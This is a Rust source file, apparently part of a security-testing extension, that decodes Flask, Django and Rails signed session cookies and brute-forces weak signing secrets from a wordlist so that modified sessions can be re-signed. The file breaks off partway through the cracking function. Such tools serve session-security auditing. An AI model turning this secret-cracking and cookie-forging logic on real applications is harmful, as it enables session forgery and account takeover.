//! Flask, Django and Rails **signed** session-cookie logic: decode a cookie,
//! crack a weak signing secret from a wordlist, and re-sign a modified
//! session. All pure, `no_std`, no dependencies but the SDK's JSON — so the
//! extension component imports nothing. Kept in its own crate so the crypto
//! is unit-tested on the host, away from the WebAssembly glue.
//!
//! The three frameworks all protect the session with an HMAC keyed by a
//! secret the server holds; a weak secret lets an attacker forge an
//! arbitrary session. This crate reproduces each framework's wire format
//! exactly (verified against Flask 3 / itsdangerous 2.2, Django 6 and
//! Rails' `ActiveSupport::MessageVerifier`), so a re-signed cookie is
//! byte-identical to the real one.
//!
//! * **Flask** — `payload.timestamp.signature`, dots. HMAC-SHA1 (default)
//!   keyed by `HMAC(secret, "cookie-session")`. Payload is base64url JSON,
//!   zlib-compressed and prefixed with `.` when that is smaller.
//! * **Django** — `data:timestamp:signature`, colons. HMAC-SHA256 (default)
//!   keyed by `SHA256(salt + "signer" + secret)`; the timestamp is base62.
//! * **Rails (signed)** — `data--signature`, where the signature is a hex
//!   HMAC-SHA1 of the base64 data. The key is the raw secret or a
//!   PBKDF2-HMAC-SHA1 key derived from `secret_key_base` (salt
//!   `"signed cookie"`, 1000 rounds, 64 bytes).
//!
//! Rails **encrypted** cookies (AES-GCM, the modern default) are detected and
//! explained but not decrypted: that needs AES, which this sandboxed
//! extension deliberately does not carry.

#![cfg_attr(not(test), no_std)]

extern crate alloc;
use alloc::format;
use alloc::string::{String, ToString};
use alloc::vec;
use alloc::vec::Vec;

use oxytalon_extension_sdk::json;

// ===========================================================================
// Encodings
// ===========================================================================

const STD: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
const URL: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

fn b64_encode(data: &[u8], alphabet: &[u8; 64], pad: bool) -> String {
    let mut out = String::new();
    for chunk in data.chunks(3) {
        let b = [
            chunk[0],
            *chunk.get(1).unwrap_or(&0),
            *chunk.get(2).unwrap_or(&0),
        ];
        let n = ((b[0] as u32) << 16) | ((b[1] as u32) << 8) | (b[2] as u32);
        out.push(alphabet[((n >> 18) & 63) as usize] as char);
        out.push(alphabet[((n >> 12) & 63) as usize] as char);
        if chunk.len() > 1 {
            out.push(alphabet[((n >> 6) & 63) as usize] as char);
        } else if pad {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(alphabet[(n & 63) as usize] as char);
        } else if pad {
            out.push('=');
        }
    }
    out
}

/// base64url, no padding (Flask and Django payloads and signatures).
pub fn b64url_encode(data: &[u8]) -> String {
    b64_encode(data, URL, false)
}

/// Standard base64, padded (Rails `strict_encode64`).
pub fn b64_std_encode(data: &[u8]) -> String {
    b64_encode(data, STD, true)
}

/// Decode base64 tolerantly: either alphabet, padding optional.
pub fn b64_decode(s: &str) -> Result<Vec<u8>, String> {
    let mut rev = [255u8; 256];
    for (i, &c) in STD.iter().enumerate() {
        rev[c as usize] = i as u8;
    }
    rev[b'-' as usize] = 62;
    rev[b'_' as usize] = 63;
    let mut bits: u32 = 0;
    let mut nbits = 0;
    let mut out = vec![];
    for &c in s.as_bytes() {
        if c == b'=' {
            break;
        }
        if c == b'\n' || c == b'\r' {
            continue;
        }
        let v = rev[c as usize];
        if v == 255 {
            return Err(format!("not base64: {:?}", c as char));
        }
        bits = (bits << 6) | v as u32;
        nbits += 6;
        if nbits >= 8 {
            nbits -= 8;
            out.push((bits >> nbits) as u8);
        }
    }
    Ok(out)
}

/// Lower-case hex of a byte string.
pub fn hex(bytes: &[u8]) -> String {
    let mut s = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        s.push_str(&format!("{b:02x}"));
    }
    s
}

const B62: &[u8; 62] = b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";

/// Django's base62 (big-endian), used for the signed timestamp.
pub fn base62_encode(mut n: u64) -> String {
    if n == 0 {
        return "0".to_string();
    }
    let mut buf = vec![];
    while n > 0 {
        buf.push(B62[(n % 62) as usize]);
        n /= 62;
    }
    buf.reverse();
    String::from_utf8(buf).unwrap()
}

pub fn base62_decode(s: &str) -> Result<u64, String> {
    let mut n: u64 = 0;
    for ch in s.bytes() {
        let v = B62
            .iter()
            .position(|&c| c == ch)
            .ok_or_else(|| format!("not base62: {:?}", ch as char))?;
        n = n
            .checked_mul(62)
            .and_then(|x| x.checked_add(v as u64))
            .ok_or("base62 overflow")?;
    }
    Ok(n)
}

/// Percent-decode a cookie value as it appears in a header (`%3D` → `=`).
pub fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            let hi = (b[i + 1] as char).to_digit(16);
            let lo = (b[i + 2] as char).to_digit(16);
            if let (Some(h), Some(l)) = (hi, lo) {
                out.push((h * 16 + l) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

// ===========================================================================
// Hashes: SHA-1 and SHA-256, HMAC, PBKDF2 (all in-crate, no dependency)
// ===========================================================================

/// Which digest a signature uses.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Digest {
    Sha1,
    Sha256,
}

impl Digest {
    pub fn out_len(self) -> usize {
        match self {
            Digest::Sha1 => 20,
            Digest::Sha256 => 32,
        }
    }
    pub fn name(self) -> &'static str {
        match self {
            Digest::Sha1 => "sha1",
            Digest::Sha256 => "sha256",
        }
    }
    pub fn hash(self, data: &[u8]) -> Vec<u8> {
        match self {
            Digest::Sha1 => sha1(data).to_vec(),
            Digest::Sha256 => sha256(data).to_vec(),
        }
    }
}

pub fn sha1(data: &[u8]) -> [u8; 20] {
    let mut h: [u32; 5] = [0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476, 0xC3D2E1F0];
    let mut msg = data.to_vec();
    let bitlen = (data.len() as u64) * 8;
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bitlen.to_be_bytes());
    for block in msg.chunks(64) {
        let mut w = [0u32; 80];
        for i in 0..16 {
            w[i] = u32::from_be_bytes([
                block[i * 4],
                block[i * 4 + 1],
                block[i * 4 + 2],
                block[i * 4 + 3],
            ]);
        }
        for i in 16..80 {
            w[i] = (w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16]).rotate_left(1);
        }
        let mut v = h;
        for (i, &wi) in w.iter().enumerate() {
            let (f, k) = match i {
                0..=19 => ((v[1] & v[2]) | ((!v[1]) & v[3]), 0x5A827999),
                20..=39 => (v[1] ^ v[2] ^ v[3], 0x6ED9EBA1),
                40..=59 => ((v[1] & v[2]) | (v[1] & v[3]) | (v[2] & v[3]), 0x8F1BBCDC),
                _ => (v[1] ^ v[2] ^ v[3], 0xCA62C1D6),
            };
            let t = v[0]
                .rotate_left(5)
                .wrapping_add(f)
                .wrapping_add(v[4])
                .wrapping_add(k)
                .wrapping_add(wi);
            v[4] = v[3];
            v[3] = v[2];
            v[2] = v[1].rotate_left(30);
            v[1] = v[0];
            v[0] = t;
        }
        for i in 0..5 {
            h[i] = h[i].wrapping_add(v[i]);
        }
    }
    let mut out = [0u8; 20];
    for i in 0..5 {
        out[i * 4..i * 4 + 4].copy_from_slice(&h[i].to_be_bytes());
    }
    out
}

const K256: [u32; 64] = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
];

pub fn sha256(data: &[u8]) -> [u8; 32] {
    let mut h: [u32; 8] = [
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
        0x5be0cd19,
    ];
    let mut msg = data.to_vec();
    let bitlen = (data.len() as u64) * 8;
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bitlen.to_be_bytes());
    for block in msg.chunks(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes([
                block[i * 4],
                block[i * 4 + 1],
                block[i * 4 + 2],
                block[i * 4 + 3],
            ]);
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16]
                .wrapping_add(s0)
                .wrapping_add(w[i - 7])
                .wrapping_add(s1);
        }
        let mut v = h;
        for i in 0..64 {
            let s1 = v[4].rotate_right(6) ^ v[4].rotate_right(11) ^ v[4].rotate_right(25);
            let ch = (v[4] & v[5]) ^ ((!v[4]) & v[6]);
            let t1 = v[7]
                .wrapping_add(s1)
                .wrapping_add(ch)
                .wrapping_add(K256[i])
                .wrapping_add(w[i]);
            let s0 = v[0].rotate_right(2) ^ v[0].rotate_right(13) ^ v[0].rotate_right(22);
            let maj = (v[0] & v[1]) ^ (v[0] & v[2]) ^ (v[1] & v[2]);
            let t2 = s0.wrapping_add(maj);
            v[7] = v[6];
            v[6] = v[5];
            v[5] = v[4];
            v[4] = v[3].wrapping_add(t1);
            v[3] = v[2];
            v[2] = v[1];
            v[1] = v[0];
            v[0] = t1.wrapping_add(t2);
        }
        for i in 0..8 {
            h[i] = h[i].wrapping_add(v[i]);
        }
    }
    let mut out = [0u8; 32];
    for i in 0..8 {
        out[i * 4..i * 4 + 4].copy_from_slice(&h[i].to_be_bytes());
    }
    out
}

/// HMAC with the chosen digest.
pub fn hmac(digest: Digest, key: &[u8], msg: &[u8]) -> Vec<u8> {
    const BLOCK: usize = 64; // both SHA-1 and SHA-256 use a 64-byte block
    let mut block = [0u8; BLOCK];
    if key.len() > BLOCK {
        let k = digest.hash(key);
        block[..k.len()].copy_from_slice(&k);
    } else {
        block[..key.len()].copy_from_slice(key);
    }
    let mut ipad = [0x36u8; BLOCK];
    let mut opad = [0x5cu8; BLOCK];
    for i in 0..BLOCK {
        ipad[i] ^= block[i];
        opad[i] ^= block[i];
    }
    let mut inner = ipad.to_vec();
    inner.extend_from_slice(msg);
    let inner_hash = digest.hash(&inner);
    let mut outer = opad.to_vec();
    outer.extend_from_slice(&inner_hash);
    digest.hash(&outer)
}

/// PBKDF2-HMAC-SHA1 (Rails signed-cookie key derivation from
/// `secret_key_base`). `dk_len` bytes, `rounds` iterations.
pub fn pbkdf2_sha1(password: &[u8], salt: &[u8], rounds: u32, dk_len: usize) -> Vec<u8> {
    let mut out = Vec::with_capacity(dk_len);
    let mut block_index: u32 = 1;
    while out.len() < dk_len {
        // U1 = HMAC(password, salt || INT(block_index))
        let mut salted = salt.to_vec();
        salted.extend_from_slice(&block_index.to_be_bytes());
        let mut u = hmac(Digest::Sha1, password, &salted);
        let mut t = u.clone();
        for _ in 1..rounds {
            u = hmac(Digest::Sha1, password, &u);
            for (ti, ui) in t.iter_mut().zip(u.iter()) {
                *ti ^= *ui;
            }
        }
        out.extend_from_slice(&t);
        block_index += 1;
    }
    out.truncate(dk_len);
    out
}

/// Constant-time-ish byte comparison (length first, then every byte).
fn eq_bytes(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

// ===========================================================================
// zlib / DEFLATE inflate (for compressed Flask and Django payloads)
// ===========================================================================

/// Inflate a zlib stream (2-byte header, raw DEFLATE, adler32 trailer).
pub fn zlib_inflate(data: &[u8]) -> Result<Vec<u8>, String> {
    if data.len() < 2 {
        return Err("zlib: too short".to_string());
    }
    // CMF/FLG: low nibble of CMF must be 8 (deflate); the trailer is ignored.
    if data[0] & 0x0f != 8 {
        return Err("zlib: not deflate".to_string());
    }
    inflate(&data[2..])
}

struct BitReader<'a> {
    data: &'a [u8],
    pos: usize,
    bit: u32,
    acc: u32,
}

impl<'a> BitReader<'a> {
    fn new(data: &'a [u8]) -> Self {
        BitReader {
            data,
            pos: 0,
            bit: 0,
            acc: 0,
        }
    }
    fn bits(&mut self, n: u32) -> Result<u32, String> {
        while self.bit < n {
            let byte = *self.data.get(self.pos).ok_or("inflate: out of input")?;
            self.acc |= (byte as u32) << self.bit;
            self.bit += 8;
            self.pos += 1;
        }
        let v = self.acc & ((1 << n) - 1);
        self.acc >>= n;
        self.bit -= n;
        Ok(v)
    }
    fn align(&mut self) {
        self.acc = 0;
        self.bit = 0;
    }
}

/// A canonical Huffman decoder built from a list of code lengths.
struct Huffman {
    counts: [u16; 16],
    symbols: Vec<u16>,
}

impl Huffman {
    fn new(lengths: &[u8]) -> Huffman {
        let mut counts = [0u16; 16];
        for &l in lengths {
            counts[l as usize] += 1;
        }
        counts[0] = 0;
        let mut offsets = [0u16; 16];
        for i in 1..16 {
            offsets[i] = offsets[i - 1] + counts[i - 1];
        }
        let mut symbols = vec![0u16; lengths.len()];
        for (sym, &l) in lengths.iter().enumerate() {
            if l != 0 {
                symbols[offsets[l as usize] as usize] = sym as u16;
                offsets[l as usize] += 1;
            }
        }
        Huffman { counts, symbols }
    }
    fn decode(&self, br: &mut BitReader) -> Result<u16, String> {
        let mut code: i32 = 0;
        let mut first: i32 = 0;
        let mut index: i32 = 0;
        for len in 1..16 {
            code |= br.bits(1)? as i32;
            let count = self.counts[len] as i32;
            if code - first < count {
                return Ok(self.symbols[(index + (code - first)) as usize]);
            }
            index += count;
            first += count;
            first <<= 1;
            code <<= 1;
        }
        Err("inflate: bad symbol".to_string())
    }
}

const LEN_BASE: [u16; 29] = [
    3, 4, 5, 6, 7, 8, 9, 10, 11, 13, 15, 17, 19, 23, 27, 31, 35, 43, 51, 59, 67, 83, 99, 115, 131,
    163, 195, 227, 258,
];
const LEN_EXTRA: [u8; 29] = [
    0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 2, 2, 2, 2, 3, 3, 3, 3, 4, 4, 4, 4, 5, 5, 5, 5, 0,
];
const DIST_BASE: [u16; 30] = [
    1, 2, 3, 4, 5, 7, 9, 13, 17, 25, 33, 49, 65, 97, 129, 193, 257, 385, 513, 769, 1025, 1537,
    2049, 3073, 4097, 6145, 8193, 12289, 16385, 24577,
];
const DIST_EXTRA: [u8; 30] = [
    0, 0, 0, 0, 1, 1, 2, 2, 3, 3, 4, 4, 5, 5, 6, 6, 7, 7, 8, 8, 9, 9, 10, 10, 11, 11, 12, 12, 13,
    13,
];

const MAX_INFLATE: usize = 4 * 1024 * 1024;

fn inflate(data: &[u8]) -> Result<Vec<u8>, String> {
    let mut br = BitReader::new(data);
    let mut out: Vec<u8> = vec![];
    loop {
        let final_block = br.bits(1)?;
        let btype = br.bits(2)?;
        match btype {
            0 => {
                br.align();
                let len = *br.data.get(br.pos).ok_or("inflate: short")? as usize
                    | ((*br.data.get(br.pos + 1).ok_or("inflate: short")? as usize) << 8);
                br.pos += 4; // LEN + NLEN
                for _ in 0..len {
                    out.push(*br.data.get(br.pos).ok_or("inflate: short stored")?);
                    br.pos += 1;
                    if out.len() > MAX_INFLATE {
                        return Err("inflate: too large".to_string());
                    }
                }
            }
            1 => {
                let (lit, dist) = fixed_tables();
                inflate_block(&mut br, &lit, &dist, &mut out)?;
            }
            2 => {
                let (lit, dist) = dynamic_tables(&mut br)?;
                inflate_block(&mut br, &lit, &dist, &mut out)?;
            }
            _ => return Err("inflate: bad block type".to_string()),
        }
        if final_block == 1 {
            break;
        }
    }
    Ok(out)
}

fn fixed_tables() -> (Huffman, Huffman) {
    let mut lit = [0u8; 288];
    for (i, l) in lit.iter_mut().enumerate() {
        *l = match i {
            0..=143 => 8,
            144..=255 => 9,
            256..=279 => 7,
            _ => 8,
        };
    }
    let dist = [5u8; 30];
    (Huffman::new(&lit), Huffman::new(&dist))
}

fn dynamic_tables(br: &mut BitReader) -> Result<(Huffman, Huffman), String> {
    let hlit = br.bits(5)? as usize + 257;
    let hdist = br.bits(5)? as usize + 1;
    let hclen = br.bits(4)? as usize + 4;
    const ORDER: [usize; 19] = [
        16, 17, 18, 0, 8, 7, 9, 6, 10, 5, 11, 4, 12, 3, 13, 2, 14, 1, 15,
    ];
    let mut cl_lengths = [0u8; 19];
    for i in 0..hclen {
        cl_lengths[ORDER[i]] = br.bits(3)? as u8;
    }
    let cl = Huffman::new(&cl_lengths);
    let mut lengths: Vec<u8> = Vec::with_capacity(hlit + hdist);
    while lengths.len() < hlit + hdist {
        let sym = cl.decode(br)?;
        match sym {
            0..=15 => lengths.push(sym as u8),
            16 => {
                let prev = *lengths.last().ok_or("inflate: repeat at start")?;
                let n = br.bits(2)? + 3;
                for _ in 0..n {
                    lengths.push(prev);
                }
            }
            17 => {
                let n = br.bits(3)? + 3;
                lengths.extend(core::iter::repeat_n(0, n as usize));
            }
            18 => {
                let n = br.bits(7)? + 11;
                lengths.extend(core::iter::repeat_n(0, n as usize));
            }
            _ => return Err("inflate: bad length code".to_string()),
        }
    }
    if lengths.len() != hlit + hdist {
        return Err("inflate: length count".to_string());
    }
    let lit = Huffman::new(&lengths[..hlit]);
    let dist = Huffman::new(&lengths[hlit..]);
    Ok((lit, dist))
}

fn inflate_block(
    br: &mut BitReader,
    lit: &Huffman,
    dist: &Huffman,
    out: &mut Vec<u8>,
) -> Result<(), String> {
    loop {
        let sym = lit.decode(br)?;
        match sym {
            0..=255 => {
                out.push(sym as u8);
                if out.len() > MAX_INFLATE {
                    return Err("inflate: too large".to_string());
                }
            }
            256 => return Ok(()),
            257..=285 => {
                let i = (sym - 257) as usize;
                let len = LEN_BASE[i] as usize + br.bits(LEN_EXTRA[i] as u32)? as usize;
                let dsym = dist.decode(br)? as usize;
                if dsym >= DIST_BASE.len() {
                    return Err("inflate: bad distance".to_string());
                }
                let d = DIST_BASE[dsym] as usize + br.bits(DIST_EXTRA[dsym] as u32)? as usize;
                if d > out.len() {
                    return Err("inflate: distance too far".to_string());
                }
                let start = out.len() - d;
                for k in 0..len {
                    out.push(out[start + k]);
                }
                if out.len() > MAX_INFLATE {
                    return Err("inflate: too large".to_string());
                }
            }
            _ => return Err("inflate: bad literal".to_string()),
        }
    }
}

// ===========================================================================
// Frameworks
// ===========================================================================

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Framework {
    Flask,
    Django,
    RailsSigned,
    RailsEncrypted,
    Unknown,
}

impl Framework {
    pub fn label(self) -> &'static str {
        match self {
            Framework::Flask => "Flask",
            Framework::Django => "Django",
            Framework::RailsSigned => "Rails (signed)",
            Framework::RailsEncrypted => "Rails (encrypted)",
            Framework::Unknown => "unknown",
        }
    }
}

/// Guess the framework from a cookie value's shape. Percent-decodes first,
/// so a value pasted straight from a `Cookie:` header works.
pub fn detect(cookie: &str) -> Framework {
    let c = percent_decode(cookie.trim());
    let c = c.trim();
    if let Some(idx) = c.rfind("--") {
        let tail = &c[idx + 2..];
        if !tail.is_empty()
            && tail.bytes().all(|b| b.is_ascii_hexdigit())
            && (tail.len() == 40 || tail.len() == 64)
        {
            return Framework::RailsSigned;
        }
        // Two or three base64 parts and no hex signature: an encrypted cookie.
        return Framework::RailsEncrypted;
    }
    if c.split(':').count() == 3 && !c.contains('.') {
        return Framework::Django;
    }
    if c.split(':').count() == 3 {
        // A compressed Django cookie starts with '.' but still uses colons.
        return Framework::Django;
    }
    let body = c.strip_prefix('.').unwrap_or(c);
    if body.split('.').count() == 3 && !c.contains(':') {
        return Framework::Flask;
    }
    Framework::Unknown
}

/// The decoded parts of a cookie.
pub struct Decoded {
    pub framework: Framework,
    /// The session payload as text (JSON when it decodes to UTF-8), or a hex
    /// dump when it is binary (e.g. Ruby Marshal).
    pub payload: String,
    pub binary: bool,
    pub compressed: bool,
    /// Unix seconds when the format carries a timestamp.
    pub timestamp: Option<u64>,
    /// The signature as it appears on the wire.
    pub signature: String,
    /// Extra labelled parts (e.g. the IV and tag of an encrypted cookie).
    pub parts: Vec<(String, String)>,
    /// A human note, e.g. why an encrypted cookie cannot be read.
    pub note: Option<String>,
}

fn payload_text(bytes: &[u8]) -> (String, bool) {
    match core::str::from_utf8(bytes) {
        Ok(s) => {
            // Pretty-print when it is JSON.
            let pretty = json::parse(s)
                .map(|j| j.to_pretty())
                .unwrap_or_else(|_| s.to_string());
            (pretty, false)
        }
        Err(_) => (hex(bytes), true),
    }
}

/// Decode a cookie's payload (base64url, zlib-compressed when prefixed `.`).
fn decode_payload_token(tok: &str) -> Result<(Vec<u8>, bool), String> {
    if let Some(rest) = tok.strip_prefix('.') {
        let raw = b64_decode(rest)?;
        Ok((zlib_inflate(&raw)?, true))
    } else {
        Ok((b64_decode(tok)?, false))
    }
}

/// Split and decode a cookie. Does not need the secret.
pub fn decode(cookie: &str) -> Result<Decoded, String> {
    let cookie = percent_decode(cookie.trim());
    let cookie = cookie.trim();
    match detect(cookie) {
        Framework::Flask => {
            let mut it = cookie.rsplitn(3, '.');
            let sig = it.next().unwrap_or("");
            let ts = it.next().ok_or("Flask: no timestamp segment")?;
            let payload = it.next().ok_or("Flask: no payload segment")?;
            let (bytes, compressed) = decode_payload_token(payload)?;
            let (text, binary) = payload_text(&bytes);
            let ts_bytes = b64_decode(ts)?;
            let timestamp = big_endian(&ts_bytes);
            Ok(Decoded {
                framework: Framework::Flask,
                payload: text,
                binary,
                compressed,
                timestamp,
                signature: sig.to_string(),
                parts: vec![],
                note: None,
            })
        }
        Framework::Django => {
            let mut it = cookie.rsplitn(3, ':');
            let sig = it.next().unwrap_or("");
            let ts = it.next().ok_or("Django: no timestamp segment")?;
            let data = it.next().ok_or("Django: no data segment")?;
            let (bytes, compressed) = decode_payload_token(data)?;
            let (text, binary) = payload_text(&bytes);
            let timestamp = base62_decode(ts).ok();
            Ok(Decoded {
                framework: Framework::Django,
                payload: text,
                binary,
                compressed,
                timestamp,
                signature: sig.to_string(),
                parts: vec![],
                note: None,
            })
        }
        Framework::RailsSigned => {
            let idx = cookie.rfind("--").unwrap();
            let data = &cookie[..idx];
            let sig = &cookie[idx + 2..];
            let bytes = b64_decode(data)?;
            let (text, binary) = payload_text(&bytes);
            Ok(Decoded {
                framework: Framework::RailsSigned,
                payload: text,
                binary,
                compressed: false,
                timestamp: None,
                signature: sig.to_string(),
                parts: vec![],
                note: if binary {
                    Some("payload is binary (likely Ruby Marshal); shown as hex".to_string())
                } else {
                    None
                },
            })
        }
        Framework::RailsEncrypted => {
            let segs: Vec<&str> = cookie.split("--").collect();
            let labels = ["ciphertext", "iv", "auth tag"];
            let mut parts = vec![];
            for (i, seg) in segs.iter().enumerate() {
                let n = b64_decode(seg).map(|b| b.len()).unwrap_or(0);
                let label = labels.get(i).copied().unwrap_or("part");
                parts.push((label.to_string(), format!("{n} bytes (base64)")));
            }
            Ok(Decoded {
                framework: Framework::RailsEncrypted,
                payload: String::new(),
                binary: true,
                compressed: false,
                timestamp: None,
                signature: String::new(),
                parts,
                note: Some(
                    "AES-GCM encrypted (Rails' modern default). Decrypting needs the \
                     secret_key_base and AES, which this extension does not carry — it \
                     only works on HMAC-signed cookies."
                        .to_string(),
                ),
            })
        }
        Framework::Unknown => Err("unrecognised cookie: not Flask, Django or Rails".to_string()),
    }
}

fn big_endian(bytes: &[u8]) -> Option<u64> {
    if bytes.is_empty() || bytes.len() > 8 {
        return None;
    }
    let mut n: u64 = 0;
    for &b in bytes {
        n = (n << 8) | b as u64;
    }
    Some(n)
}

// ---- verifying a candidate secret -----------------------------------------

/// How a secret is turned into the HMAC key and which digest signs.
#[derive(Clone, Debug)]
pub struct Recipe {
    pub framework: Framework,
    pub digest: Digest,
    /// For Django: the signer salt (default `"django.core.signing"`).
    pub django_salt: String,
    /// For Rails: whether the secret is used raw or PBKDF2-derived.
    pub rails_pbkdf2: bool,
}

impl Recipe {
    fn describe(&self) -> String {
        match self.framework {
            Framework::Flask => format!("Flask, HMAC-{}", self.digest.name()),
            Framework::Django => {
                format!(
                    "Django, HMAC-{}, salt {:?}",
                    self.digest.name(),
                    self.django_salt
                )
            }
            Framework::RailsSigned => {
                if self.rails_pbkdf2 {
                    format!(
                        "Rails signed, HMAC-{}, PBKDF2 key (secret_key_base)",
                        self.digest.name()
                    )
                } else {
                    format!(
                        "Rails signed, HMAC-{}, raw key (secret_token)",
                        self.digest.name()
                    )
                }
            }
            _ => "—".to_string(),
        }
    }
}

/// The standard recipes to try for a framework, most likely first.
pub fn recipes_for(framework: Framework, django_salt: &str) -> Vec<Recipe> {
    match framework {
        Framework::Flask => vec![
            Recipe {
                framework,
                digest: Digest::Sha1,
                django_salt: String::new(),
                rails_pbkdf2: false,
            },
            Recipe {
                framework,
                digest: Digest::Sha256,
                django_salt: String::new(),
                rails_pbkdf2: false,
            },
        ],
        Framework::Django => vec![
            Recipe {
                framework,
                digest: Digest::Sha256,
                django_salt: django_salt.to_string(),
                rails_pbkdf2: false,
            },
            Recipe {
                framework,
                digest: Digest::Sha1,
                django_salt: django_salt.to_string(),
                rails_pbkdf2: false,
            },
        ],
        Framework::RailsSigned => vec![
            Recipe {
                framework,
                digest: Digest::Sha1,
                django_salt: String::new(),
                rails_pbkdf2: true,
            },
            Recipe {
                framework,
                digest: Digest::Sha1,
                django_salt: String::new(),
                rails_pbkdf2: false,
            },
            Recipe {
                framework,
                digest: Digest::Sha256,
                django_salt: String::new(),
                rails_pbkdf2: true,
            },
            Recipe {
                framework,
                digest: Digest::Sha256,
                django_salt: String::new(),
                rails_pbkdf2: false,
            },
        ],
        _ => vec![],
    }
}

/// Flask's derived key: `HMAC(secret, "cookie-session")` with the digest.
fn flask_key(secret: &[u8], digest: Digest) -> Vec<u8> {
    hmac(digest, secret, b"cookie-session")
}

/// Django's `salted_hmac` key: `digest(salt + "signer" + secret)`.
fn django_key(secret: &[u8], salt: &str, digest: Digest) -> Vec<u8> {
    let mut m = salt.as_bytes().to_vec();
    m.extend_from_slice(b"signer");
    m.extend_from_slice(secret);
    digest.hash(&m)
}

/// Rails' PBKDF2 key from `secret_key_base` (salt `"signed cookie"`).
fn rails_key(secret: &[u8], pbkdf2: bool) -> Vec<u8> {
    if pbkdf2 {
        pbkdf2_sha1(secret, b"signed cookie", 1000, 64)
    } else {
        secret.to_vec()
    }
}

/// Recompute the signature for a cookie under a recipe and a candidate
/// secret, and say whether it matches the one on the wire.
pub fn verify(cookie: &str, secret: &str, recipe: &Recipe) -> bool {
    let cookie = percent_decode(cookie.trim());
    let cookie = cookie.trim();
    match recipe.framework {
        Framework::Flask => {
            let idx = match cookie.rfind('.') {
                Some(i) => i,
                None => return false,
            };
            let signed_value = &cookie[..idx];
            let sig = &cookie[idx + 1..];
            let key = flask_key(secret.as_bytes(), recipe.digest);
            let mac = hmac(recipe.digest, &key, signed_value.as_bytes());
            eq_bytes(b64url_encode(&mac).as_bytes(), sig.as_bytes())
        }
        Framework::Django => {
            let idx = match cookie.rfind(':') {
                Some(i) => i,
                None => return false,
            };
            let signed_value = &cookie[..idx];
            let sig = &cookie[idx + 1..];
            let key = django_key(secret.as_bytes(), &recipe.django_salt, recipe.digest);
            let mac = hmac(recipe.digest, &key, signed_value.as_bytes());
            eq_bytes(b64url_encode(&mac).as_bytes(), sig.as_bytes())
        }
        Framework::RailsSigned => {
            let idx = match cookie.rfind("--") {
                Some(i) => i,
                None => return false,
            };
            let signed_value = &cookie[..idx];
            let sig = &cookie[idx + 2..];
            let key = rails_key(secret.as_bytes(), recipe.rails_pbkdf2);
            let mac = hmac(recipe.digest, &key, signed_value.as_bytes());
            eq_bytes(hex(&mac).as_bytes(), sig.to_ascii_lowercase().as_bytes())
        }
        _ => false,
    }
}

/// What a crack found.
#[derive(Debug)]
pub struct Cracked {
    pub secret: String,
    pub recipe: Recipe,
    pub tried: usize,
}

impl Cracked {
    pub fn recipe_text(&self) -> String {
        self.recipe.describe()
    }
}

/// Try every secret in the wordlist against the cookie, under the standard
/// recipes for its framework. Returns the first secret that validates.
pub fn crack(cookie: &str, wordlist: &[&str], django_salt: &str) -> Result<Cracked, String> {
    let framework = detect(cookie);
    let recipes = recipes_for(framework, django_salt);
    if recipes.is_empty() {
        return Err(match framework {
            Framework::RailsEncrypted => {
                "this is an encrypted Rails cookie; there is no HMAC to crack".to_string()
            }
            _ => "unrecognised cookie: not a signed Flask, Django or Rails cookie".to_string(),
        });
    }
    let mut tried = 0usize;
    for &secret in wordlist {
        let secret = secret.trim();
        if secret.is_empty() {
            continue;
        }
        tried += 1;
        for recipe in &recipes {
            if verify(cookie, secret, recipe) {
                return Ok(Cracked {
